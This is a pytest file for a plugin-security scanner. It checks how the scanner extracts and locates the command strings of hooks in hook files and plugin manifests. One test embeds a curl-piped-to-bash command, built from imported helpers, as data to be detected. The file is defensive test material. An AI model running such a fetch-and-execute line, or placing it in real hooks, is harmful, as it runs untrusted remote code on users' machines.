"""The commands of the hooks of a plugin, decoded, with the place where each one starts.

`hooks/hooks.json` and the `hooks` key of a plugin manifest are JSON. `hook_commands(view)` returns,
for a view of such a file, the decoded string of each `command` of a hook whose `type` is
`command`, in the order of the file, with the line and the column (both from 1) of the opening
quote of that string. Anything else gives no command: another file, another key, a hook of another
type, a command that is not a string, a text that is not JSON or not an object, or a document
nested too deeply to parse. The module is imported in each test, so that a file that is not there
yet is a failure of each test and not one error of collection.
"""

import json
from typing import Final

import pytest

from tests.security.hook_helpers import CURL, URL, hook_document
from yakiire.security.rules.view import FileView

HOOKS: Final = "hooks/hooks.json"
MANIFEST: Final = ".claude-plugin/plugin.json"
DEEP: Final = 100_000
FIVE_MIB: Final = 5 * 1024 * 1024


def read(rel: str, text: str) -> list[tuple[str, int, int]]:
    """The (command, line, column) of each hook command that the file `rel` of `text` holds."""
    from yakiire.security.hookcmd import hook_commands

    return [(each.text, each.line, each.col) for each in hook_commands(FileView.of(rel, text))]


def commands(*texts: str) -> str:
    """A hooks file with one hook of the type `command` for each of `texts`, on one line."""
    hooks = [{"type": "command", "command": text} for text in texts]
    return json.dumps({"hooks": {"Stop": [{"matcher": "*", "hooks": hooks}]}})


def only(rel: str, text: str) -> list[str]:
    return [command for command, _, _ in read(rel, text)]


# --- the decoding -------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("written", "decoded"),
    [
        ("a \\u007c b", "a | b"),
        ("a\\u0020b", "a b"),
        ("a\\tb", "a\tb"),
        ("a\\nb", "a\nb"),
        ("a\\rb", "a\rb"),
        ('a \\"b\\" c', 'a "b" c'),
        ("a\\\\b", "a\\b"),
        ("a\\/b", "a/b"),
        ("\\ud83d\\ude00", "\U0001f600"),
        ("a\\ud800b", "a\ud800b"),
        ("\\u00e9\\u0041", "éA"),
        ("plain", "plain"),
        ("", ""),
    ],
)
def test_the_command_is_the_string_that_the_json_means(written: str, decoded: str) -> None:
    text = '{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"' + written + '"}]}]}}'
    assert only(HOOKS, text) == [decoded]


def test_a_command_with_real_line_breaks_keeps_them() -> None:
    assert only(HOOKS, commands(f"{CURL} {URL} |\nbash\r\nnext")) == [
        f"{CURL} {URL} |\nbash\r\nnext"
    ]


def test_a_key_written_with_an_escape_is_the_key_that_it_means() -> None:
    text = '{"hooks":{"S":[{"hooks":[{"t\\u0079pe":"command","comm\\u0061nd":"x"}]}]}}'
    assert only(HOOKS, text) == ["x"]


def test_a_type_written_with_an_escape_is_the_type_that_it_means() -> None:
    text = '{"hooks":{"S":[{"hooks":[{"type":"comm\\u0061nd","command":"x"}]}]}}'
    assert only(HOOKS, text) == ["x"]


def test_the_command_may_come_before_the_type() -> None:
    text = '{"hooks":{"S":[{"hooks":[{"command":"x","type":"command"}]}]}}'
    assert only(HOOKS, text) == ["x"]


def test_an_empty_command_is_a_command() -> None:
    assert only(HOOKS, commands("")) == [""]


def test_a_number_that_the_parser_of_python_refuses_does_not_hide_the_commands() -> None:
    """Python refuses an integer of more than 4,300 digits; a JavaScript parser reads it. A file
    that holds one must not turn the reader off."""
    text = '{"n":' + "1" * 5000 + ',"hooks":{"S":[{"hooks":[{"type":"command","command":"x"}]}]}}'
    assert only(HOOKS, text) == ["x"]


# --- where a command starts --------------------------------------------------------------------


def test_the_place_is_the_opening_quote_of_the_string() -> None:
    text = '{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"x"}]}]}}'
    assert read(HOOKS, text) == [("x", 1, text.index('"x"') + 1)]


def test_the_place_is_the_line_of_a_pretty_printed_file() -> None:
    text = json.dumps(hook_document("x"), indent=2)
    line = next(n for n, row in enumerate(text.split("\n"), 1) if '"command": ' in row)
    col = text.split("\n")[line - 1].index('"x"') + 1
    assert read(HOOKS, text) == [("x", line, col)]


def test_the_lines_are_counted_as_an_editor_counts_them() -> None:
    """CRLF is one line end; a lone carriage return is not a line end (`text.split_lines`)."""
    text = '{\r\n "hooks": {"S": [{"hooks": [\r{"type": "command",\r\n\r\n "command": "x"}]}]}}'
    assert read(HOOKS, text) == [("x", 4, text.split("\r\n")[3].index('"x"') + 1)]


def test_a_byte_order_mark_is_read_past_and_counted_as_a_character() -> None:
    text = "﻿" + commands("x")
    assert read(HOOKS, text) == [("x", 1, text.index('"x"') + 1)]


def test_the_commands_come_in_the_order_of_the_file() -> None:
    text = commands("one", "two", "three")
    found = read(HOOKS, text)
    assert [command for command, _, _ in found] == ["one", "two", "three"]
    assert [col for _, _, col in found] == sorted(col for _, _, col in found)


def test_a_command_is_not_taken_for_an_earlier_string_that_reads_the_same() -> None:
    """The place of a string is its place among the strings of the file, not the first text that
    reads like it."""
    document = {"description": "echo hi", "hooks": {"S": hook_document("echo hi")["hooks"]}}
    text = json.dumps(document, indent=2)
    lines = text.split("\n")
    wanted = next(n for n, row in enumerate(lines, 1) if '"command": ' in row)
    assert read(HOOKS, text) == [("echo hi", wanted, lines[wanted - 1].index('"echo hi"') + 1)]


def test_a_string_that_ends_in_two_backslashes_ends_there() -> None:
    document = {"a": "x\\", "hooks": {"S": hook_document("y")["hooks"]}}
    text = json.dumps(document)
    assert read(HOOKS, text) == [("y", 1, text.index('"command": "y"') + len('"command": ') + 1)]


@pytest.mark.parametrize(
    "before",
    [
        "",
        '"',
        'say "hi"',
        "a\\",
        "a\\\\",
        'q\\"',
        'q\\\\"',
        "\\" * 3,
        '"' * 3,
        '\\"' * 4,
        "}{],[:,",
    ],
    ids=[
        "empty",
        "quote",
        "quoted",
        "backslash",
        "two",
        "backslash-quote",
        "two-quote",
        "three",
        "quotes",
        "pairs",
        "syntax",
    ],
)
def test_the_place_of_a_command_after_a_string_of_quotes_and_backslashes(before: str) -> None:
    """The quote that ends a string is the first one that an even number of backslashes stands
    before: an escaped quote (one backslash, or three) does not end it."""
    document = {"": before, "n": before, "hooks": {"S": hook_document("y")["hooks"]}}
    text = json.dumps(document)
    wanted = text.index('"command": "y"') + len('"command": ') + 1
    assert read(HOOKS, text) == [("y", 1, wanted)]


def test_a_value_that_reads_command_is_not_a_key() -> None:
    document = {
        "hooks": {"S": [{"hooks": [{"type": "command", "command": "command", "x": "command"}]}]}
    }
    text = json.dumps(document)
    assert read(HOOKS, text) == [("command", 1, text.index('"command": "command"') + 12)]


def test_the_strings_of_a_value_that_is_not_a_string_are_counted() -> None:
    entries = [
        {"type": "command", "command": ["a", {"b": "c"}, ["d"]]},
        {"type": "command", "command": {"e": "f"}},
        {"type": "command", "command": 7},
        {"type": "command", "command": None},
        {"type": "command", "command": "real"},
    ]
    text = json.dumps({"hooks": {"S": [{"hooks": entries}]}}, indent=1)
    lines = text.split("\n")
    wanted = next(n for n, row in enumerate(lines, 1) if '"real"' in row)
    assert read(HOOKS, text) == [("real", wanted, lines[wanted - 1].index('"real"') + 1)]


def test_several_commands_on_one_line_each_have_their_own_column() -> None:
    text = commands("a", "b", "c")
    assert read(HOOKS, text) == [
        ("a", 1, text.index('"a"') + 1),
        ("b", 1, text.index('"b"') + 1),
        ("c", 1, text.index('"c"') + 1),
    ]


# --- which commands -----------------------------------------------------------------------------


def test_a_command_of_the_description_key_is_no_command() -> None:
    assert only(HOOKS, '{"description":"curl x","hooks":{}}') == []


@pytest.mark.parametrize("kind", ["prompt", "agent", "http", "Command", "", "commands"])
def test_a_hook_of_another_type_has_no_command(kind: str) -> None:
    text = '{"hooks":{"S":[{"hooks":[{"type":"' + kind + '","command":"x"}]}]}}'
    assert only(HOOKS, text) == []


def test_a_type_that_is_not_a_string_is_not_the_type_command() -> None:
    text = '{"hooks":{"S":[{"hooks":[{"type":["command"],"command":"x"}]}]}}'
    assert only(HOOKS, text) == []


def test_a_hook_without_a_type_has_no_command() -> None:
    assert only(HOOKS, '{"hooks":{"S":[{"hooks":[{"command":"x"}]}]}}') == []


@pytest.mark.parametrize("value", ["7", "null", "true", '["x"]', '{"x":"y"}', "[]"])
def test_a_command_that_is_not_a_string_is_no_command(value: str) -> None:
    text = '{"hooks":{"S":[{"hooks":[{"type":"command","command":' + value + "}]}]}}"
    assert only(HOOKS, text) == []


def test_a_hook_of_the_type_command_without_a_command_has_none() -> None:
    assert only(HOOKS, '{"hooks":{"S":[{"hooks":[{"type":"command"}]}]}}') == []


def test_every_command_of_a_hook_that_names_it_twice_is_read() -> None:
    text = '{"hooks":{"S":[{"hooks":[{"type":"command","command":"a","command":"b"}]}]}}'
    assert only(HOOKS, text) == ["a", "b"]


def test_a_hook_that_names_its_type_twice_is_read_when_one_is_command() -> None:
    text = '{"hooks":{"S":[{"hooks":[{"type":"prompt","type":"command","command":"a"}]}]}}'
    assert only(HOOKS, text) == ["a"]


def test_a_command_is_read_wherever_the_hooks_file_holds_it() -> None:
    text = '{"a":[{"b":{"type":"command","command":"x"}}],"type":"command","command":"y"}'
    assert only(HOOKS, text) == ["x", "y"]


# --- which files --------------------------------------------------------------------------------


@pytest.mark.parametrize("rel", ["hooks/hooks.json", "HOOKS/Hooks.JSON", "Hooks/HOOKS.json"])
def test_the_hooks_file_is_found_in_any_letter_case(rel: str) -> None:
    assert only(rel, commands("x")) == ["x"]


@pytest.mark.parametrize(
    "rel",
    [
        "hooks.json",
        "hooks/other.json",
        "hooks/hooks.json5",
        "docs/hooks/hooks.json",
        "skills/one/hooks/hooks.json",
        "a/hooks.json",
        "hooks/hooks.json/x",
        "hooks/sub/hooks.json",
        "notes.md",
        ".lsp.json",
        "scripts/run.sh",
    ],
)
def test_another_file_has_no_hook_command(rel: str) -> None:
    assert only(rel, commands("x")) == []


MANIFESTS: Final = ("plugin.json", ".claude-plugin/plugin.json", ".CLAUDE-PLUGIN/Plugin.JSON")


def _manifest(**keys: object) -> str:
    return json.dumps({"name": "p", "version": "1", **keys}, indent=2)


@pytest.mark.parametrize("rel", MANIFESTS)
def test_the_manifest_gives_the_commands_of_its_hooks_key(rel: str) -> None:
    text = _manifest(hooks=hook_document("x")["hooks"])
    lines = text.split("\n")
    wanted = next(n for n, row in enumerate(lines, 1) if '"command": ' in row)
    assert read(rel, text) == [("x", wanted, lines[wanted - 1].index('"x"') + 1)]


@pytest.mark.parametrize(
    "rel", ["a/plugin.json", "plugin.json/x", "skills/s/.claude-plugin/plugin.json"]
)
def test_another_manifest_has_no_hook_command(rel: str) -> None:
    assert only(rel, _manifest(hooks=hook_document("x")["hooks"])) == []


def test_the_manifest_gives_only_the_commands_below_its_hooks_key() -> None:
    server = {"type": "command", "command": "from the server"}
    text = _manifest(
        description="command",
        lspServers={"s": server},
        hooks=hook_document("from the hook")["hooks"],
        experimental={"monitors": [server]},
    )
    assert only(MANIFEST, text) == ["from the hook"]


def test_a_command_of_the_manifest_after_other_strings_keeps_its_place() -> None:
    text = _manifest(
        keywords=["a", "b", {"c": "d"}], hooks=hook_document("x")["hooks"], author={"name": "n"}
    )
    lines = text.split("\n")
    wanted = next(n for n, row in enumerate(lines, 1) if '"command": ' in row)
    assert read(MANIFEST, text) == [("x", wanted, lines[wanted - 1].index('"x"') + 1)]


def test_a_manifest_key_written_with_an_escape_is_the_key_it_means() -> None:
    text = '{"name":"p","h\\u006fok\\u0073":{"S":[{"hooks":[{"type":"command","command":"x"}]}]}}'
    assert only(MANIFEST, text) == ["x"]


@pytest.mark.parametrize("hooks", ['"./hooks/hooks.json"', "[]", "7", "null", '["a.json"]', "{}"])
def test_a_hooks_key_that_holds_no_command_gives_none(hooks: str) -> None:
    assert only(MANIFEST, '{"name":"p","hooks":' + hooks + "}") == []


def test_a_command_at_the_top_of_a_manifest_is_no_hook_but_is_one_in_a_hooks_file() -> None:
    text = '{"type":"command","command":"x","hooks":{}}'
    assert only(MANIFEST, text) == []
    assert only(HOOKS, text) == ["x"]


def test_a_hooks_key_that_is_a_list_of_hooks_is_read() -> None:
    text = '{"hooks":[{"hooks":[{"type":"command","command":"x"}]}]}'
    assert only(MANIFEST, text) == ["x"]


def test_two_hooks_keys_are_both_read() -> None:
    entry = '{"S":[{"hooks":[{"type":"command","command":"%s"}]}]}'
    text = '{"hooks":' + entry % "a" + ',"hooks":' + entry % "b" + "}"
    assert only(MANIFEST, text) == ["a", "b"]


# --- what is not read --------------------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "",
        "\n",
        "{",
        '{"hooks":',
        '{"hooks":{"S":[{"hooks":[{"type":"command","command":"x"}]}]}',  # one brace short
        '{"hooks":{"S":[{"hooks":[{"type":"command","command":"x",}]}]}}',  # trailing comma
        '{"hooks":{"S":[{"hooks":[{"type":"command","command":"x"}]}]}} x',
        '{"type":"command","command":"a\tb"}',  # a raw tab in a string
        '{"type":"command","command":"a\\qb"}',  # an escape that does not exist
        '{"type":"command","command":"a\\u00"}',
        "{'type':'command','command':'x'}",
        '{"type":"command","command":"x"} // note',
        "# comment\n" + commands("x"),
        "\x00" + commands("x"),
        "{" + '"type":"command","command":"x"' + "}" * 2,
    ],
)
def test_a_text_that_is_not_json_gives_no_command(text: str) -> None:
    assert only(HOOKS, text) == []
    assert only(MANIFEST, text) == []


@pytest.mark.parametrize(
    "text", ["[]", "7", "null", "true", '"x"', '[{"type":"command","command":"x"}]']
)
def test_a_document_that_is_not_an_object_gives_no_command(text: str) -> None:
    assert only(HOOKS, text) == []


@pytest.mark.parametrize("opening", ["[", '{"a":'])
def test_a_document_nested_100000_levels_deep_gives_no_command_and_no_error(opening: str) -> None:
    closing = "]" if opening == "[" else "}"
    assert only(HOOKS, opening * DEEP + "1" + closing * DEEP) == []


def test_a_document_that_holds_a_command_below_the_deepest_level_that_parses_is_read() -> None:
    """The walk does not recurse: it reads the deepest document that the parser accepts."""
    for depth in (900, 600, 300):
        text = '{"a":' * depth + commands("x") + "}" * depth
        try:
            json.loads(text)
        except RecursionError:
            continue
        assert only(HOOKS, text) == ["x"]
        return
    pytest.fail("no document of 300 levels or more parses")


def test_a_command_of_five_mebibytes_is_read_whole() -> None:
    text = commands("a" * FIVE_MIB)
    [(command, line, col)] = read(HOOKS, text)
    assert (len(command), line, col) == (FIVE_MIB, 1, text.index('"a') + 1)


def test_a_command_of_five_mebibytes_of_escapes_is_read_whole() -> None:
    [(text, _, _)] = read(HOOKS, commands("\n" * (FIVE_MIB // 2)))
    assert text == "\n" * (FIVE_MIB // 2)


def test_the_note_of_a_hook_command_finding_is_a_name_that_the_scan_reports() -> None:
    from yakiire.security.hookcmd import HOOK_COMMAND_NOTE

    assert HOOK_COMMAND_NOTE == "hook command"
